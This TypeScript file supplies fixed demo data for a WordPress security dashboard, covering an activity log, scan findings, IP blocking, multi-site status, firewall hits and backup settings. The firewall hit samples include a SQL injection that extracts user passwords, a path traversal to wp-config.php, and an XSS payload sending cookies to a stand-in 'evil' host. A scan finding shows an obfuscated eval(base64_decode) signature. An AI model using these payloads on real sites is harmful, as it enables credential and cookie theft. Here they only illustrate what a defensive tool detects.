import type { SecurityActivity, SecurityBackups, SecurityBlocking, SecurityFirewall, SecurityFleet, SecurityScans } from './types'

/* Demo data for the activity log, the scans and the blocking settings: fixed values (documentation addresses
   203.0.113.0/24, 198.51.100.0/24 and 2001:db8::/32 only), the same on every render and in tests. */

export function demoSecurityActivity(): SecurityActivity {
  const items: SecurityActivity['items'] = [
    { at: '2026-11-30T08:02:11Z', actor: 'editor.anna', action: 'signin', object: 'editor.anna', detail: 'two-step', ip: '203.0.113.24', country: 'TR' },
    { at: '2026-11-30T08:15:40Z', actor: 'editor.anna', action: '2fa.passkey-added', object: 'editor.anna', detail: '', ip: '203.0.113.24', country: 'TR' },
    { at: '2026-11-29T22:41:05Z', actor: '', action: 'account.locked', object: 'admin', detail: '', ip: '198.51.100.77', country: 'NL' },
    { at: '2026-11-29T14:09:12Z', actor: 'owner', action: 'user.role', object: 'support.cem', detail: 'author → editor', ip: '203.0.113.5', country: 'TR' },
    { at: '2026-11-29T14:05:00Z', actor: 'owner', action: 'user.created', object: 'support.cem', detail: 'author', ip: '203.0.113.5', country: 'TR' },
    { at: '2026-11-28T03:00:21Z', actor: 'cron', action: 'core.updated', object: 'core', detail: '6.9.1', ip: '', country: '' },
    { at: '2026-11-28T03:00:19Z', actor: 'cron', action: 'plugin.updated', object: 'bbpress/bbpress.php', detail: '', ip: '', country: '' },
    { at: '2026-11-27T11:30:44Z', actor: 'owner', action: 'option.changed', object: 'users_can_register', detail: '0 → 1', ip: '2001:db8::14', country: 'DE' },
    { at: '2026-11-27T11:31:02Z', actor: 'owner', action: 'option.changed', object: 'users_can_register', detail: '1 → 0', ip: '2001:db8::14', country: 'DE' },
    { at: '2026-11-26T16:20:33Z', actor: 'owner', action: '2fa.reset', object: 'editor.anna', detail: '', ip: '203.0.113.5', country: 'TR' },
    { at: '2026-11-26T09:12:00Z', actor: 'wp-cli', action: 'plugin.activated', object: 'kui-forms/kui-forms.php', detail: '', ip: '', country: '' },
    { at: '2026-11-25T19:48:16Z', actor: 'editor.anna', action: 'signin.new-device', object: 'editor.anna', detail: 'Firefox / Linux, DE', ip: '2001:db8::77', country: 'DE' },
  ]
  return { keepDays: 90, items }
}

export function demoSecurityScans({ findings = true }: { findings?: boolean } = {}): SecurityScans {
  return {
    runs: [
      {
        kind: 'files', at: '2026-11-30T02:00:04Z', checked: 8423,
        findings: findings
          ? [
              { rule: 'eval-decoded', where: 'wp-content/plugins/old-gallery/inc/cache.php', detail: 'eval(base64_decode("ZXZhbChnemluZmxhdGUo…' },
              { rule: 'core-modified', where: 'wp-includes/version.php', detail: 'Differs from the official WordPress 6.9.1' },
              { rule: 'code-in-uploads', where: 'wp-content/uploads/2026/11/thumb.php', detail: 'A code file in uploads (uploads never hold code)' },
            ]
          : [],
      },
      { kind: 'db', at: '2026-11-30T02:00:31Z', checked: 10805, findings: findings ? [{ rule: 'hidden-links', where: 'post #412', detail: '<div style="display:none"><a href="https://pills.example/">' }] : [] },
      { kind: 'vuln', at: '2026-11-30T02:00:40Z', checked: 6, findings: findings ? [{ rule: 'update', where: 'plugin bbpress/bbpress.php', detail: '2.6.11 → 2.6.12 available' }, { rule: 'file-editor', where: 'settings', detail: 'The theme and plugin code editors are on.' }] : [] },
    ],
  }
}

export function demoSecurityBlocking(): SecurityBlocking {
  return {
    nets: ['198.51.100.0/24', '2001:db8:dead::/48'],
    agents: ['mj12bot', 'petalbot'],
    crawlers: true,
    countries: ['KP'],
    reputation: true,
    lists: [
      { source: 'spamhaus', ranges: 1560, updatedAt: '2026-11-30T04:17:00Z', expired: false, error: '' },
      { source: 'feed', ranges: 42, updatedAt: '2026-11-30T05:23:00Z', expired: false, error: '' },
    ],
    today: { address: 14, agent: 3, 'fake-crawler': 27, country: 5, reputation: 61 },
    selfIp: '203.0.113.5',
  }
}

export function demoSecurityFleet(): SecurityFleet {
  const scans = (files: number, db: number, vuln: number) => [
    { kind: 'files' as const, at: '2026-11-30T02:00:04Z', findings: files },
    { kind: 'db' as const, at: '2026-11-30T02:00:31Z', findings: db },
    { kind: 'vuln' as const, at: '2026-11-30T02:00:40Z', findings: vuln },
  ]
  return {
    generatedAt: '2026-11-30T09:00:00Z',
    sites: [
      { name: 'Example Store', url: 'https://store.example.com', adminUrl: '#', reachable: true, error: '', checkedAt: '2026-11-30T09:00:00Z', version: '1.6.1', tone: 'ok', integrityOpen: 0, healthOpen: 0, week: { refusals: 412, failedSignIns: 38, spam: 91, bans: 17, blocked: 230 }, scans: scans(0, 0, 0) },
      { name: 'Example Docs', url: 'https://docs.example.com', adminUrl: '#', reachable: true, error: '', checkedAt: '2026-11-30T09:00:00Z', version: '1.6.1', tone: 'ok', integrityOpen: 0, healthOpen: 0, week: { refusals: 35, failedSignIns: 2, spam: 4, bans: 3, blocked: 12 }, scans: scans(0, 0, 2) },
      { name: 'Example Blog', url: 'https://blog.example.org', adminUrl: '#', reachable: true, error: '', checkedAt: '2026-11-30T09:00:00Z', version: '1.6.0', tone: 'critical', integrityOpen: 1, healthOpen: 0, week: { refusals: 88, failedSignIns: 150, spam: 12, bans: 41, blocked: 66 }, scans: scans(3, 1, 0) },
      { name: 'Example Shop (new)', url: 'https://shop.example.net', adminUrl: '', reachable: true, error: '', checkedAt: '2026-11-30T09:00:00Z', version: '1.6.1', tone: 'off', integrityOpen: 0, healthOpen: 0, week: { refusals: 0, failedSignIns: 0, spam: 0, bans: 0, blocked: 0 }, scans: [] },
      { name: 'Example Events', url: 'https://events.example.com', adminUrl: '#', reachable: false, error: 'The key was refused (HTTP 403).', checkedAt: null, version: '', tone: 'off', integrityOpen: 0, healthOpen: 0, week: { refusals: 0, failedSignIns: 0, spam: 0, bans: 0, blocked: 0 }, scans: [] },
    ],
  }
}

export function demoSecurityFirewall({ mode = 'learn' }: { mode?: 'off' | 'learn' | 'block' } = {}): SecurityFirewall {
  return {
    mode,
    learnUntil: mode === 'learn' ? '2026-12-07T09:00:00Z' : null,
    early: mode !== 'off',
    blockedToday: mode === 'block' ? 31 : 0,
    learnedToday: mode === 'learn' ? 12 : 0,
    rate: { all: 240, notfound: 60, action: 'throttle' },
    challenge: true,
    fastCounter: mode !== 'off',
    limitedToday: 4,
    feed: { on: true, issuedAt: '2026-11-30T05:23:00Z', rules: 7, disabled: mode === 'block' ? ['xss-tags'] : [], error: mode === 'off' ? 'HTTP 503' : '' },
    hits: [
      { at: '2026-11-30T08:41:12Z', outcome: mode === 'block' ? 'blocked' : 'learned', rules: 'sqli-union', method: 'GET', path: '/shop/', param: 'orderby', excerpt: "price' union select user_pass from wp_users-- -", ip: '198.51.100.23', country: 'NL', ref: '7f3a91c2' },
      { at: '2026-11-30T07:02:55Z', outcome: mode === 'block' ? 'blocked' : 'learned', rules: 'lfi-sensitive', method: 'GET', path: '/', param: 'file', excerpt: '../../../wp-config.php', ip: '203.0.113.77', country: 'US', ref: '0b44d1e9' },
      { at: '2026-11-29T22:15:03Z', outcome: mode === 'block' ? 'blocked' : 'learned', rules: 'xss-script', method: 'POST', path: '/wp-json/forms/v1/submit', param: 'message', excerpt: '<script>fetch("//evil/?c="+document.cookie)</script>', ip: '2001:db8::99', country: 'DE', ref: 'c912ee01' },
    ],
    allow: mode === 'block' ? [{ rule: 'xss-tags', param: 'svg_icon', path: '/wp-json/builder/v1/' }] : [],
  }
}

export function demoSecurityBackups({ state = 'on' }: { state?: 'on' | 'running' | 'empty' | 'failed' } = {}): SecurityBackups {
  const empty = state === 'empty'
  return {
    configured: !empty,
    on: !empty,
    error: '',
    next: empty ? null : '2026-12-01T00:17:00Z',
    storage: {
      endpoint: empty ? '' : 'https://s3.eu-central-1.amazonaws.com',
      region: 'eu-central-1',
      bucket: empty ? '' : 'example-backups',
      prefix: '',
      defaultPrefix: 'store.example.com/',
      access: empty ? '' : 'AKIAEXAMPLEEXAMPLE00',
      secretSaved: !empty,
      hour: 3,
      keepDays: 30,
      maxMb: 256,
      exclude: empty ? [] : ['wp-content/uploads/videos'],
    },
    queued: false,
    running: state === 'running' ? { kind: 'backup', phase: 'upload', done: 8412, total: 21730, uploaded: 96 } : null,
    recovery: empty ? '' : 'kuib1-EXAMPLEexampleEXAMPLEexampleEXAMPLEexample123',
    snapshots: empty
      ? []
      : [
          { key: 'store.example.com/snapshots/20261130-001702.kuib', takenAt: '2026-11-30T00:17:02Z' },
          { key: 'store.example.com/snapshots/20261129-001705.kuib', takenAt: '2026-11-29T00:17:05Z' },
          { key: 'store.example.com/snapshots/20261128-001659.kuib', takenAt: '2026-11-28T00:16:59Z' },
        ],
    runs: empty
      ? []
      : [
          state === 'failed'
            ? { at: '2026-11-30T00:17:00Z', ok: false, files: 0, uploaded: 0, bytes: 0, skipped: 0, error: 'listing failed (HTTP 403 SignatureDoesNotMatch)' }
            : { at: '2026-11-30T00:17:00Z', ok: true, files: 21730, uploaded: 112, bytes: 48_234_496, skipped: 2, error: '' },
          { at: '2026-11-29T00:17:00Z', ok: true, files: 21698, uploaded: 87, bytes: 31_457_280, skipped: 2, error: '' },
          { at: '2026-11-28T00:17:00Z', ok: true, files: 21655, uploaded: 21655, bytes: 2_147_483_648, skipped: 2, error: '' },
        ],
  }
}
